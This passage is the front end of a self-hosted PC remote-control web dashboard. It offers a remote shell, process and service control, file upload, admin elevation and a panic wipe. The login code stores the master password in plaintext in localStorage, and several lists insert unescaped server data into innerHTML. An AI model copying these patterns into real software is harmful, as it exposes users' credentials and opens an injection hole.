        <button onclick="toggleDashboardFullscreen()" style="margin-top:22px;flex:0 0 160px">
          ⛶ Fullscreen Mode
        </button>
      </div>
    </div>

    <!-- Touchpad Trackpad -->
    <div class="card">
      <h2>🖱️ Virtual Touchpad Trackpad</h2>
      <div style="display:flex;gap:12px">
        <div id="pad" style="flex:1;height:220px;background:var(--surface-inset);border:1px dashed var(--border-card-hover);border-radius:16px;touch-action:none;display:flex;align-items:center;justify-content:center;color:var(--text-muted);user-select:none;font-weight:600">
          Touch &amp; Drag to Move Cursor · Tap to Click
        </div>
        <div id="scroll" style="width:54px;height:220px;background:var(--surface-inset);border:1px dashed var(--border-card-hover);border-radius:16px;touch-action:none;display:flex;align-items:center;justify-content:center;color:var(--text-muted);user-select:none;font-size:20px">
          ↕
        </div>
      </div>
      <div class="grid" style="margin-top:12px">
        <button onclick="click_('left')">Left Click</button>
        <button onclick="click_('left',true)">Double Click</button>
        <button onclick="click_('right')">Right Click</button>
      </div>
    </div>

    <!-- Virtual Keyboard -->
    <div class="card">
      <h2>⌨️ Virtual Keyboard Remote</h2>
      <input id="typed" placeholder="Type text to send to PC…">
      <div class="row">
        <button onclick="typeText(false)">⌨ Type Text</button>
        <button class="acc" onclick="typeText(true)">Type + Enter</button>
      </div>
      <div class="grid" style="margin-top:12px">
        <button onclick="key('enter')">Enter</button>
        <button onclick="key('backspace')">⌫ Backspace</button>
        <button onclick="key('esc')">Esc</button>
        <button onclick="key('tab')">Tab</button>
        <button onclick="key('space')">Space</button>
        <button onclick="key('delete')">Delete</button>
        <button onclick="key('left')">← Left</button>
        <button onclick="key('up')">↑ Up</button>
        <button onclick="key('down')">↓ Down</button>
        <button onclick="key('right')" style="grid-column:2">→ Right</button>
        <button onclick="key('alt+tab')">Alt+Tab</button>
        <button onclick="key('win+d')">Desktop</button>
        <button onclick="key('alt+f4')">Alt+F4</button>
        <button onclick="key('ctrl+c')">Copy</button>
        <button onclick="key('ctrl+v')">Paste</button>
        <button onclick="key('ctrl+z')">Undo</button>
        <button onclick="key('f11')">Fullscreen</button>
        <button onclick="key('f5')">Refresh</button>
        <button onclick="key('ctrl+shift+esc')">Task Mgr</button>
      </div>
    </div>

    <!-- Sliders & Media -->
    <div class="card">
      <h2>🎚️ Master Hardware &amp; Media Sliders</h2>
      <div class="grid" style="margin-bottom:14px">
        <button onclick="media('prev')">⏮ Prev</button>
        <button onclick="media('play_pause')">⏯ Play/Pause</button>
        <button onclick="media('next')">⏭ Next</button>
        <button onclick="media('vol_down',3)">🔉 Volume −</button>
        <button onclick="media('mute')">🔇 Mute</button>
        <button onclick="media('vol_up',3)">🔊 Volume +</button>
      </div>
      <div style="margin-top:14px">
        <div style="display:flex;justify-content:space-between;font-size:12px;color:var(--text-muted);margin-bottom:6px">
          <span>🔊 Master Volume</span><span id="volVal">50%</span>
        </div>
        <input id="vol" type="range" min="0" max="100" onchange="setVol(this.value);$('volVal').textContent=this.value+'%'">
      </div>
      <div style="margin-top:14px">
        <div style="display:flex;justify-content:space-between;font-size:12px;color:var(--text-muted);margin-bottom:6px">
          <span>🔆 Monitor Brightness</span><span id="briVal">100%</span>
        </div>
        <input id="bri" type="range" min="0" max="100" onchange="setBri(this.value);$('briVal').textContent=this.value+'%'">
      </div>
    </div>

    <!-- Power Management -->
    <div class="card">
      <h2>⏻ Power &amp; Sleep Controls</h2>
      <div class="grid">
        <button class="red" onclick="pw('shutdown','Shut down')">⏻ Shut Down</button>
        <button class="red" onclick="pw('restart','Restart')">🔄 Restart</button>
        <button onclick="pw('sleep','Sleep')">🌙 Sleep</button>
        <button onclick="pw('hibernate','Hibernate')">💤 Hibernate</button>
        <button onclick="pw('lock','Lock')">🔒 Lock Screen</button>
        <button onclick="pw('logoff','Log off')">👤 Sign Out</button>
      </div>
      <div class="row" style="margin-top:12px;gap:8px">
        <button class="red" style="font-weight:700;flex:1" onclick="emergencyLockdown()">🚨 Emergency Lockdown</button>
        <button class="red" style="font-weight:700;flex:1;background:rgba(239,68,68,0.15);border:1px solid rgba(239,68,68,0.4)" onclick="remoteUninstall()">🗑️ 1-Click Clean Uninstall</button>
      </div>
      <div class="row" style="margin-top:8px">
        <button class="acc" style="flex:1" onclick="checkUpdate()">🔄 Check GitHub Updates</button>
      </div>
    </div>
  </div>


  <!-- 6. PROCESSES TAB -->
  <div id="tab-procs" class="tab-content" style="display:none">
    <div class="card">
      <div style="display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px;margin-bottom:14px">
        <div>
          <h2 style="margin:0">⚡ Live Task &amp; Process Manager</h2>
          <span id="procSummary" style="font-size:12px;color:var(--text-muted)">Loading process metrics…</span>
        </div>
        <div style="display:flex;gap:8px;align-items:center">
          <label style="display:flex;align-items:center;gap:6px;font-size:12px;color:var(--text-muted);cursor:pointer">
            <input type="checkbox" id="autoProcRefresh" onchange="toggleAutoProcRefresh(this.checked)"> Auto-Refresh (3s)
          </label>
          <button class="btn acc" style="padding:6px 12px;font-size:12px" onclick="loadProcesses()">🔄 Refresh</button>
        </div>
      </div>

      <!-- Controls: Filter & Sort -->
      <div class="row" style="gap:10px;margin-bottom:14px">
        <input id="procSearch" placeholder="🔍 Search by process name or PID…" oninput="filterProcesses()" style="flex:2">
        <select id="procSort" onchange="loadProcesses()" style="flex:1">
          <option value="mem">Sort by Memory (Highest)</option>
          <option value="cpu">Sort by CPU (Highest)</option>
          <option value="name">Sort by Name (A-Z)</option>
        </select>
      </div>

      <!-- Process Table -->
      <div style="max-height:550px;overflow-y:auto;border:1px solid var(--border-card);border-radius:12px">
        <table style="width:100%;border-collapse:collapse;font-size:12px;text-align:left">
          <thead>
            <tr style="background:var(--surface-inset);color:var(--text-muted);border-bottom:1px solid var(--border-card)">
              <th style="padding:10px 14px">Name / PID</th>
              <th style="padding:10px 14px">CPU %</th>
              <th style="padding:10px 14px">Memory</th>
              <th style="padding:10px 14px">Status</th>
              <th style="padding:10px 14px;text-align:right">Actions</th>
            </tr>
          </thead>
          <tbody id="procTableBody">
            <!-- Dynamic Rows -->
          </tbody>
        </table>
      </div>
    </div>
  </div>



  <!-- 7. NETWORK PORTS TAB -->
  <div id="tab-ports" class="tab-content" style="display:none">
    <div class="card">
      <div style="display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px;margin-bottom:14px">
        <div>
          <h2 style="margin:0">🌐 Active Listening Ports &amp; Sockets</h2>
          <span id="portsSummary" style="font-size:12px;color:var(--text-muted)">Scanning network bindings…</span>
        </div>
        <button class="btn acc" style="padding:6px 12px;font-size:12px" onclick="loadPorts()">🔄 Scan Ports</button>
      </div>

      <div class="row" style="gap:10px;margin-bottom:14px">
        <input id="portSearch" placeholder="🔍 Filter by port number or process name…" oninput="filterPorts()" style="flex:1">
      </div>

      <div style="max-height:550px;overflow-y:auto;border:1px solid var(--border-card);border-radius:12px">
        <table style="width:100%;border-collapse:collapse;font-size:12px;text-align:left">
          <thead>
            <tr style="background:var(--surface-inset);color:var(--text-muted);border-bottom:1px solid var(--border-card)">
              <th style="padding:10px 14px">Port</th>
              <th style="padding:10px 14px">Protocol</th>
              <th style="padding:10px 14px">Bind Address</th>
              <th style="padding:10px 14px">Process / PID</th>
              <th style="padding:10px 14px;text-align:right">Action</th>
            </tr>
          </thead>
          <tbody id="portsTableBody"></tbody>
        </table>
      </div>
    </div>
  </div>

  <!-- 8. WINDOWS & LINUX SERVICES TAB -->
  <div id="tab-services" class="tab-content" style="display:none">
    <div class="card">
      <div style="display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px;margin-bottom:14px">
        <div>
          <h2 style="margin:0">⚙️ Services &amp; Daemons Manager</h2>
          <span id="servicesSummary" style="font-size:12px;color:var(--text-muted)">Querying service manager…</span>
        </div>
        <button class="btn acc" style="padding:6px 12px;font-size:12px" onclick="loadServices()">🔄 Refresh Services</button>
      </div>

      <div class="row" style="gap:10px;margin-bottom:14px">
        <input id="serviceSearch" placeholder="🔍 Search service by name or identifier…" oninput="filterServices()" style="flex:1">
      </div>

      <div style="max-height:550px;overflow-y:auto;border:1px solid var(--border-card);border-radius:12px">
        <table style="width:100%;border-collapse:collapse;font-size:12px;text-align:left">
          <thead>
            <tr style="background:var(--surface-inset);color:var(--text-muted);border-bottom:1px solid var(--border-card)">
              <th style="padding:10px 14px">Display Name / Service</th>
              <th style="padding:10px 14px">Startup Type</th>
              <th style="padding:10px 14px">Status</th>
              <th style="padding:10px 14px;text-align:right">Controls</th>
            </tr>
          </thead>
          <tbody id="servicesTableBody"></tbody>
        </table>
      </div>
    </div>
  </div>


    <!-- 6. FILES & DRIVES TAB -->
  <div id="tab-files" class="tab-content" style="display:none">
    <div class="card">
      <h2><span>📁 Storage Drives &amp; File Manager</span></h2>
      <div id="drives" style="display:flex;gap:8px;flex-wrap:wrap;margin-bottom:12px"></div>
      <div style="display:flex;justify-content:space-between;align-items:center;background:var(--surface-inset);border:1px solid var(--border-card);padding:10px 14px;border-radius:12px;margin-bottom:12px;font-family:var(--font-mono);font-size:12px">
        <span id="fpath" style="word-break:break-all">/</span>
        <label class="btn acc" style="padding:4px 10px;font-size:11px;cursor:pointer">
          ⬆ Upload File <input id="upf" type="file" multiple style="display:none" onchange="upload()">
        </label>
      </div>
      <div id="files" style="max-height:420px;overflow-y:auto;display:flex;flex-direction:column;gap:6px"></div>
    </div>
  </div>

  <!-- 8. SECURITY & AUDIT TAB -->
  <div id="tab-security" class="tab-content" style="display:none">
    <div class="card">
      <h2><span>🛡️ Security Hardening &amp; Defense in Depth</span></h2>

      <div class="stat-box" style="margin-bottom:16px">
        <div class="stat-header">
          <span>📱 Connected Devices &amp; Revocable Sessions</span>
          <button class="btn" style="padding:2px 8px;font-size:11px" onclick="loadDevices()">🔄 Refresh</button>
        </div>
        <p style="color:var(--text-muted);font-size:13px;margin:6px 0 10px">
          JWT session tokens expire after 1 hour. Revoke untrusted or lost devices immediately.
        </p>
        <div id="deviceList" style="display:flex;flex-direction:column;gap:8px;max-height:220px;overflow-y:auto"></div>
      </div>

      <div class="stat-box" style="margin-bottom:16px">
        <div class="stat-header">
          <span>📜 Comprehensive Audit Trail (IP, ASN &amp; Timestamps)</span>
          <button class="btn" style="padding:2px 8px;font-size:11px" onclick="loadAuditLogs()">🔄 Refresh</button>
        </div>
        <p style="color:var(--text-muted);font-size:13px;margin:6px 0 10px">
          Every remote command, login attempt, file operation, and service manipulation is permanently audited.
        </p>
        <div id="auditLogList" style="max-height:260px;overflow-y:auto;display:flex;flex-direction:column;gap:6px;font-family:var(--font-mono);font-size:11px"></div>
      </div>

      <div class="stat-box" style="border:1px solid rgba(239,68,68,0.4);background:rgba(239,68,68,0.05)">
        <div class="stat-header"><span style="color:var(--red)">💥 Emergency Panic Wipe (--nuke)</span></div>
        <p style="color:var(--text-muted);font-size:13px;margin:8px 0 12px">
          Tears down all tunnels immediately, drops Windows Firewall exceptions, zeroes and deletes credentials, stops watchdog, and terminates this server agent.
        </p>
        <button class="red" style="font-weight:700" onclick="triggerPanicNuke()">🔥 Emergency Panic Wipe PC Credentials</button>
      </div>
    </div>
  </div>
  <!-- 7. TERMINAL TAB -->
  <div id="tab-terminal" class="tab-content" style="display:none">
    <div class="card">
      <h2>
        <span>💻 Remote Terminal Console</span>
        <span id="adminB" class="badge badge-green">USER CONSOLE</span>
      </h2>
      <div id="termLocked" style="display:none;background:var(--surface-inset);padding:16px;border-radius:14px;border:1px solid var(--border-card);text-align:center">
        <div style="font-weight:700;margin-bottom:6px">🔒 Terminal Protected</div>
        <p style="color:var(--text-muted);font-size:13px;margin:0 0 12px">Re-enter master password to authorize administrative shell:</p>
        <div class="row" style="max-width:320px;margin:auto">
          <input id="tpw" type="password" placeholder="Master Password">
          <button class="acc" onclick="termUnlock()" style="flex:0 0 90px">Unlock</button>
        </div>
      </div>
      
      <div id="termOn" style="display:none">
        <div style="display:flex;justify-content:space-between;align-items:center;font-size:12px;color:var(--text-muted);margin-bottom:8px">
          <span>Working Dir: <b id="tcwd" style="font-family:var(--font-mono);color:var(--text-main)">...</b></span>
          <div style="display:flex;gap:8px;align-items:center">
            <select id="tshell" class="pill-select" style="padding:3px 8px;font-size:11px"></select>
            <button class="red" style="padding:3px 8px;font-size:11px" onclick="termLock()">Lock</button>
          </div>
        </div>
        <pre id="tout" style="background:#05070d;color:#38bdf8;font-family:var(--font-mono);font-size:12px;padding:12px;border-radius:12px;height:280px;overflow-y:auto;white-space:pre-wrap;border:1px solid var(--border-card)"></pre>
        <div class="row">
          <input id="tcmd" placeholder="Enter shell command (e.g. dir, ping google.com, netstat)..." style="font-family:var(--font-mono)">
          <button class="acc" onclick="termRun()" style="flex:0 0 90px">Run</button>
        </div>
      </div>

      <div id="termOff" style="display:none;color:var(--red);padding:10px">
        Terminal is disabled in config.json.
      </div>
    </div>
  </div>
</div>

<div id="toast"></div>

<!-- ==========================================================================
     CLIENT SCRIPTS: AUTH, WEBSOCKET / HTTP, HARDWARE & THEMES
     ========================================================================== -->
<script>
const $ = id => document.getElementById(id);
const toast = msg => {
  const t = $('toast');
  t.textContent = msg;
  t.style.display = 'block';
  clearTimeout(t._tm);
  t._tm = setTimeout(() => t.style.display = 'none', 3500);
};

/* ================= THEME ENGINE ================= */
function setTheme(name) {
  document.documentElement.setAttribute('data-theme', name);
  localStorage.setItem('pxn_theme', name);
  if ($('themePickerHeader')) $('themePickerHeader').value = name;
  if ($('themePickerRemote')) $('themePickerRemote').value = name;
}
// Init theme from storage
const savedTheme = localStorage.getItem('pxn_theme') || 'cyber';
setTheme(savedTheme);

/* ================= FULLSCREEN HELPERS ================= */
function toggleDashboardFullscreen() {
  if (!document.fullscreenElement) {
    document.documentElement.requestFullscreen().then(() => {
      $('fsIcon').textContent = '✕';
    }).catch(() => toast('Fullscreen mode not permitted'));
  } else {
    document.exitFullscreen().then(() => {
      $('fsIcon').textContent = '⛶';
    });
  }
}
document.addEventListener('fullscreenchange', () => {
  const isFs = !!document.fullscreenElement;
  $('fsIcon').textContent = isFs ? '✕' : '⛶';
  const overlay = $('streamOverlayBar');
  if (overlay) overlay.style.display = (isFs && document.fullscreenElement === $('screenContainer')) ? 'flex' : 'none';
});

function toggleStreamFullscreen() {
  const container = $('screenContainer');
  if (!document.fullscreenElement) {
    container.requestFullscreen().then(() => {
      $('streamOverlayBar').style.display = 'flex';
      toast('Press ESC or tap ✕ to exit fullscreen');
    }).catch(() => toast('Stream fullscreen not permitted'));
  } else {
    document.exitFullscreen();
  }
}

/* ================= API CALL WRAPPER ================= */
async function api(path, body = null, method = 'POST') {
  const headers = { 'Content-Type': 'application/json' };
  const token = localStorage.getItem('pxn_jwt_token');
  if (token) headers['Authorization'] = 'Bearer ' + token;
  const opt = { method: body ? method : 'GET', headers };
  if (body) opt.body = JSON.stringify(body);
  try {
    const res = await fetch('/api/' + path, opt);
    if (res.status === 401) {
      localStorage.removeItem('pxn_jwt_token');
      show(false);
      return { error: 'Unauthorized' };
    }
    setHostConnectionStatus(true);
    return await res.json();
  } catch (err) {
    setHostConnectionStatus(false);
    throw err;
  }
}

/* ================= CONNECTION MONITOR & RECONNECT ================= */
let isServerOnline = true;
function setHostConnectionStatus(online) {
  if (isServerOnline === online) return;
  isServerOnline = online;
  const banner = $('reconnectBanner');
  if (!online) {
    banner.style.display = 'block';
  } else {
    banner.style.display = 'none';
  }
}

/* Heartbeat check */
setInterval(async () => {
  if ($('main').style.display !== 'none') {
    try {
      const res = await fetch('/api/stats');
      if (res.ok) {
        setHostConnectionStatus(true);
      } else if (res.status === 401) {
        attemptAutoConnect();
      }
    } catch (e) {
      setHostConnectionStatus(false);
    }
  }
}, 4000);

/* ================= AUTH & AUTO-CONNECT ================= */
function show(ok) {
  $('login').style.display = ok ? 'none' : 'block';
  $('main').style.display = ok ? 'block' : 'none';
  if (ok) {
    init();
    updateHostServerPills();
    checkAdminElevationStatus();
    loadDevices();
  }
}

async function checkAdminElevationStatus() {
  try {
    const res = await api('system/admin_status');
    const badge = $('adminBadge');
    const btn = $('btnRequestAdmin');
    if (res && res.is_admin) {
      if (badge) { badge.style.display = 'inline-block'; badge.textContent = '🛡️ ADMIN ELEVATED'; }
      if (btn) { btn.style.display = 'none'; }
    } else {
      if (badge) { badge.style.display = 'none'; }
      if (btn) { btn.style.display = 'inline-block'; }
    }
  } catch(e) {}
}

async function requestAdminElevation() {
  if (!confirm('Prompt Windows UAC to elevate Project-X-Nano to Administrator privileges?\n\nThe server process will briefly restart with elevated rights.')) return;
  try {
    toast('Requesting UAC Elevation...');
    const res = await api('system/elevate', {}, 'POST');
    if (res.ok) {
      toast('✓ ' + res.msg);
      setTimeout(() => {
        location.reload();
      }, 3500);
    } else {
      toast('⚠️ ' + (res.error || 'Failed to request elevation'));
    }
  } catch (e) {
    toast('Elevation request dispatched.');
    setTimeout(() => { location.reload(); }, 3500);
  }
}

let gDeviceId = localStorage.getItem('pxn_device_id') || ('dev_' + Math.random().toString(36).substring(2, 10));
localStorage.setItem('pxn_device_id', gDeviceId);

async function login() {
  const pwInput = $('pw');
  const remember = $('chkRemember') ? $('chkRemember').checked : true;

  let pw = pwInput ? pwInput.value : '';
  if (!pw && remember) {
    pw = localStorage.getItem('pxn_saved_pw') || '';
  }

  if (!pw) {
    toast('⚠️ Please enter Master Password');
    if (pwInput) pwInput.focus();
    return;
  }

  try {
    const d = await api('login', {
      password: pw,
      remember: remember,
      device_id: gDeviceId,
      device_name: navigator.userAgent.includes('Mobile') ? 'Mobile Device' : 'Desktop Browser'
    });

    if (d.ok) {
      if (remember) {
        localStorage.setItem('pxn_remember', 'true');
        localStorage.setItem('pxn_saved_pw', pw);
      } else {
        localStorage.removeItem('pxn_remember');
        localStorage.removeItem('pxn_saved_pw');
      }

      if (d.token) {
        localStorage.setItem('pxn_jwt_token', d.token);
      }

      if (pwInput) pwInput.value = '';
      show(true);
      toast('⚡ Connected to Host PC');
    } else {
      toast('❌ ' + (d.error || 'Authentication Failed'));
    }
  } catch (e) {
    toast('❌ Connection failed');
  }
}

async function attemptAutoConnect() {
  const remember = localStorage.getItem('pxn_remember') !== 'false';
  const savedToken = localStorage.getItem('pxn_jwt_token');

  if (savedToken) {
    try {
      const d = await api('stats');
      if (!d.error) {
        show(true);
        toast('⚡ Session restored');
        return;
      }
    } catch(e) {}
  }

  if (remember) {
    const savedPw = localStorage.getItem('pxn_saved_pw');
    if (savedPw && $('pw') && !$('pw').value) {
      $('pw').value = savedPw;
    }
  }
}

async function logout() {
  localStorage.removeItem('pxn_jwt_token');
  await api('logout', {});
  show(false);
}

/* ================= DEVICES & SESSIONS ================= */
let registeredDevicesData = [];

async function loadDevices() {
  const d = await api('devices');
  registeredDevicesData = d.devices || [];
  if ($('tabDeviceCount')) $('tabDeviceCount').textContent = registeredDevicesData.length;

  // Render in Security tab
  const list = $('deviceList');
  if (list) {
    if (!registeredDevicesData.length) {
      list.innerHTML = '<span style="color:var(--text-muted)">No registered devices.</span>';
    } else {
      list.innerHTML = registeredDevicesData.map(dev => `
        <div style="display:flex;justify-content:space-between;align-items:center;padding:8px 12px;background:var(--surface-inset);border-radius:10px;border:1px solid var(--border-card)">
          <div>
            <div style="font-weight:700;font-size:12px">${dev.name} ${dev.id === gDeviceId ? '<span style="color:var(--accent)">(This Device)</span>' : ''}</div>
            <div style="font-size:11px;color:var(--text-muted);font-family:var(--font-mono)">IP/Host: ${dev.host || dev.last_ip || 'N/A'} | Last: ${dev.last_active || 'N/A'}</div>
          </div>
          <div>
            ${dev.revoked ? '<span class="badge badge-yellow">REVOKED</span>' : `<button class="red" style="padding:3px 8px;font-size:11px" onclick="revokeDevice('${dev.id}')">Revoke</button>`}
          </div>
        </div>
      `).join('');
    }
  }

  // Render in Dedicated Devices tab
  const devTable = $('activeDevicesTable');
  if (devTable) {
    if (!registeredDevicesData.length) {
      devTable.innerHTML = '<span style="color:var(--text-muted);padding:10px 0">No devices registered. Click "➕ Register Device" to add an active controller.</span>';
    } else {
      devTable.innerHTML = registeredDevicesData.map(dev => {
        const isCurrent = dev.id === gDeviceId;
        const statusBadge = dev.revoked ? '<span class="badge badge-yellow">REVOKED</span>' : '<span class="badge badge-green">ACTIVE</span>';
        return `
          <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 14px;background:var(--surface-inset);border-radius:12px;border:1px solid var(--border-card)">
            <div>
              <div style="font-weight:700;font-size:13px;display:flex;align-items:center;gap:8px">
                📱 ${dev.name} ${isCurrent ? '<span class="badge badge-green">CURRENT CONTROLLER</span>' : statusBadge}
              </div>
              <div style="font-size:11px;color:var(--text-muted);font-family:var(--font-mono);margin-top:4px">
                Host/IP: ${dev.host || dev.last_ip || 'Local'} · Last active: ${dev.last_active || 'Now'}
              </div>
            </div>
            <div style="display:flex;gap:6px">
              ${dev.host && !isCurrent ? `<button class="acc" style="padding:4px 10px;font-size:11px" onclick="connectToRemoteDevice('${dev.host}')">🔄 Switch</button>` : ''}
              <button class="red" style="padding:4px 10px;font-size:11px" onclick="deleteDevice('${dev.id}', '${dev.name}')">🗑️ Remove</button>
            </div>
          </div>
        `;
      }).join('');
    }
  }
}

async function saveNewDevice() {
  const name = $('newDevName').value.trim();
  const host = $('newDevHost').value.trim();
  if (!name || !host) {
    toast('Enter device name and IP/Host');
    return;
  }
  const r = await api('devices/register', { name, host });
  if (r.ok) {
    $('newDevName').value = '';
    $('newDevHost').value = '';
    $('devAddBox').style.display = 'none';
    toast(r.msg);
    loadDevices();
  } else {
    toast('⚠️ ' + (r.error || 'Failed to register device'));
  }
}

async function connectToRemoteDevice(host) {
  if (!confirm(`Switch active connection target to: ${host}?`)) return;
  let targetUrl = host;
  if (!targetUrl.startsWith('http://') && !targetUrl.startsWith('https://')) {
    targetUrl = 'http://' + targetUrl;
  }
  if (!targetUrl.includes(':', targetUrl.indexOf('://') + 3)) {
    targetUrl += ':8765';
  }
  window.location.href = targetUrl;
}

async function deleteDevice(id, name) {
  const pw = prompt(`VERIFICATION REQUIRED: Enter master password to permanently remove device "${name}":`);
  if (!pw) return;
  const d = await api('devices/delete', { device_id: id, password: pw });
  if (d.ok) {
    toast(d.msg || 'Device removed');
    loadDevices();
  } else {
    toast('⚠️ ' + (d.error || 'Removal failed'));
  }
}

async function revokeDevice(id) {
  if (!confirm('Revoke session access for this device?')) return;
  const d = await api('devices/revoke', { device_id: id });
  toast(d.msg || d.error);
  loadDevices();
}

/* ================= AUDIT LOGS ================= */
async function loadAuditLogs() {
  const d = await api('audit/logs');
  const list = $('auditLogList');
  if (!list) return;
  if (!d.logs || !d.logs.length) {
    list.innerHTML = '<span style="color:var(--text-muted)">No audit records yet.</span>';
    return;
  }
  list.innerHTML = d.logs.map(log => `
    <div style="padding:6px 10px;background:var(--surface-inset);border-radius:8px;border:1px solid var(--border-card)">
      <span style="color:var(--accent)">[${log.timestamp || 'RECENT'}]</span>
      <span style="color:#a855f7">[${log.ip || 'LAN'} - ${log.asn || 'LOCAL'}]</span>
      <span style="color:var(--text-main)">${typeof log.action === 'string' ? log.action : JSON.stringify(log.action)}</span>
    </div>
  `).join('');
}

/* ================= PANIC WIPE ================= */
async function triggerPanicNuke() {
  const pw = prompt('⚠️ EMERGENCY PANIC WIPE: All tunnels dropped, credentials securely wiped, agent killed. Type master password to confirm:');
  if (!pw) return;
  try {
    const d = await api('panic/nuke', { password: pw });
    alert(d.msg || 'PANIC WIPE ENGAGED');
    location.reload();
  } catch(e) {
    alert('Panic wipe signal dispatched.');
    location.reload();
  }
}


function updateHostServerPills() {
  const hostIp = location.hostname;
  const port = location.port || '8765';
  $('srvLanUrl').textContent = `http://${hostIp}:${port}`;
  // Check Cloudflare tunnel URL if any
  fetch('/api/tunnel/url').then(r => r.json()).then(d => {
    if (d.public_url) {
      $('srvTunnelUrl').textContent = d.public_url;
    }
  }).catch(()=>{});
}

function copyText(str) {
  navigator.clipboard ? navigator.clipboard.writeText(str).then(() => toast('✓ Copied: ' + str)) : prompt('Copy URL:', str);
}

/* ================= TAB NAVIGATION ================= */



/* ================= CODER TOOLS & DIAGNOSTICS ================= */

// 1. Bi-directional Clipboard
async function pullClipboard() {
  toast("Reading remote PC clipboard…");
  try {
    const res = await api('clipboard');
    if (res.ok) {
      $('clipText').value = res.text || '';
      toast("✓ Remote clipboard loaded");
    } else {
      toast("⚠ " + (res.error || "Failed to read clipboard"));
    }
  } catch(e) { toast("⚠ Error loading clipboard"); }
}

async function pushClipboard() {
  const text = $('clipText').value;
  try {
    const res = await api('clipboard', { text: text }, 'POST');
    if (res.ok) toast("✓ PC Clipboard updated!");
    else toast("⚠ " + (res.error || "Failed to push clipboard"));
  } catch(e) { toast("⚠ Error setting clipboard"); }
}

function copyLocalClip() {
  const text = $('clipText').value;
  if (!text) return;
  navigator.clipboard.writeText(text).then(() => toast("✓ Copied to phone/browser!")).catch(() => toast("Copy failed"));
}

// 2. Active Network Ports
let rawPorts = [];
async function loadPorts() {
  $('portsSummary').textContent = "Scanning active listening ports…";
  try {
    const res = await api('network/ports');
    if (res.ok && res.ports) {
      rawPorts = res.ports;
      $('portsSummary').textContent = `${res.total} Active Listening Ports`;
      renderPorts(rawPorts);
    }
  } catch(e) { $('portsSummary').textContent = "Error scanning ports"; }
}

function filterPorts() {
  const q = ($('portSearch').value || '').toLowerCase().trim();
  if (!q) { renderPorts(rawPorts); return; }
  const filtered = rawPorts.filter(p => 
    String(p.port).includes(q) || (p.process || '').toLowerCase().includes(q) || (p.bind || '').includes(q)
  );
  renderPorts(filtered);
}

function renderPorts(list) {
  const tbody = $('portsTableBody');
  if (!tbody) return;
  tbody.innerHTML = '';
  if (!list.length) {
    tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;padding:24px;color:var(--text-muted)">No matching ports found</td></tr>';
    return;
  }
  list.forEach(p => {
    const tr = document.createElement('tr');
    tr.style.borderBottom = '1px solid var(--border-card)';
    tr.innerHTML = `
      <td style="padding:10px 14px">
        <span style="font-family:var(--font-mono);font-weight:700;color:var(--accent-cyan);font-size:13px">:${p.port}</span>
      </td>
      <td style="padding:10px 14px">
        <span style="padding:2px 6px;border-radius:4px;font-size:10px;font-weight:700;background:rgba(59,130,246,0.15);color:#60a5fa">${p.proto}</span>
      </td>
      <td style="padding:10px 14px;font-family:var(--font-mono);color:var(--text-muted)">${p.bind}</td>
      <td style="padding:10px 14px">
        <div style="font-weight:600">${p.process}</div>
        <div style="font-size:11px;color:var(--text-muted);font-family:var(--font-mono)">PID: ${p.pid || 'N/A'}</div>
      </td>
      <td style="padding:10px 14px;text-align:right">
        ${p.pid && p.pid > 4 ? `<button class="btn red" style="padding:4px 8px;font-size:11px" onclick="killPort(${p.port}, ${p.pid})">Free Port</button>` : '<span style="color:var(--text-muted);font-size:11px">System</span>'}
      </td>
    `;
    tbody.appendChild(tr);
  });
}

async function killPort(port, pid) {
  if (!confirm(`Free port :${port} by terminating PID ${pid}?`)) return;
  const res = await api('network/kill_port', { port: port, pid: pid }, 'POST');
  if (res.ok) {
    toast("✓ " + res.msg);
    loadPorts();
  } else {
    toast("⚠ " + (res.error || "Failed to free port"));
  }
}

// 3. Services Manager
let rawServices = [];
async function loadServices() {
  $('servicesSummary').textContent = "Querying services…";
  try {
    const res = await api('services');
    if (res.ok && res.services) {
      rawServices = res.services;
      $('servicesSummary').textContent = `${res.total} Services Registered`;
      renderServices(rawServices);
    }
  } catch(e) { $('servicesSummary').textContent = "Error loading services"; }
}

function filterServices() {
  const q = ($('serviceSearch').value || '').toLowerCase().trim();
  if (!q) { renderServices(rawServices); return; }
  const filtered = rawServices.filter(s => 
    s.display.toLowerCase().includes(q) || s.name.toLowerCase().includes(q)
  );
  renderServices(filtered);
}

function renderServices(list) {
  const tbody = $('servicesTableBody');
  if (!tbody) return;
  tbody.innerHTML = '';
  if (!list.length) {
    tbody.innerHTML = '<tr><td colspan="4" style="text-align:center;padding:24px;color:var(--text-muted)">No matching services found</td></tr>';
    return;
  }
  list.forEach(s => {
    const isRunning = s.status === 'Running';
    const statusColor = isRunning ? '#10b981' : '#64748b';
    const tr = document.createElement('tr');
    tr.style.borderBottom = '1px solid var(--border-card)';
    tr.innerHTML = `
      <td style="padding:10px 14px">
        <div style="font-weight:600">${s.display}</div>
        <div style="font-size:11px;color:var(--text-muted);font-family:var(--font-mono)">${s.name}</div>
      </td>
      <td style="padding:10px 14px;color:var(--text-muted)">${s.startup}</td>
      <td style="padding:10px 14px">
        <span style="padding:2px 8px;border-radius:12px;font-size:10px;font-weight:700;background:${statusColor}22;color:${statusColor}">${s.status.toUpperCase()}</span>
      </td>
      <td style="padding:10px 14px;text-align:right">
        <div style="display:flex;gap:6px;justify-content:flex-end">
          ${isRunning ? 
            `<button class="btn red" style="padding:4px 8px;font-size:11px" onclick="serviceAction('${s.name}', 'stop')">Stop</button>
             <button class="btn" style="padding:4px 8px;font-size:11px" onclick="serviceAction('${s.name}', 'restart')">Restart</button>` :
            `<button class="btn acc" style="padding:4px 8px;font-size:11px" onclick="serviceAction('${s.name}', 'start')">Start</button>`
          }
        </div>
      </td>
    `;
    tbody.appendChild(tr);
  });
}

async function serviceAction(name, action) {
  toast(`${action.toUpperCase()} service: ${name}…`);
  const res = await api('services/action', { name: name, action: action }, 'POST');
  if (res.ok) {
    toast("✓ " + res.msg);
    setTimeout(loadServices, 1200);
  } else {
    toast("⚠ " + (res.error || "Action failed"));
  }
}

// 4. Per-Core Hardware Telemetry
async function updateHardwareTelemetry() {
  try {
    const res = await api('hardware/telemetry');
    if (res.ok) {
      if ($('hwFreq') && res.cpu_freq) {
        $('hwFreq').textContent = `${res.cpu_freq} MHz · ${res.cores.length} Cores`;
      }
      const container = $('coreBars');
      if (container && res.cores) {
        container.innerHTML = '';
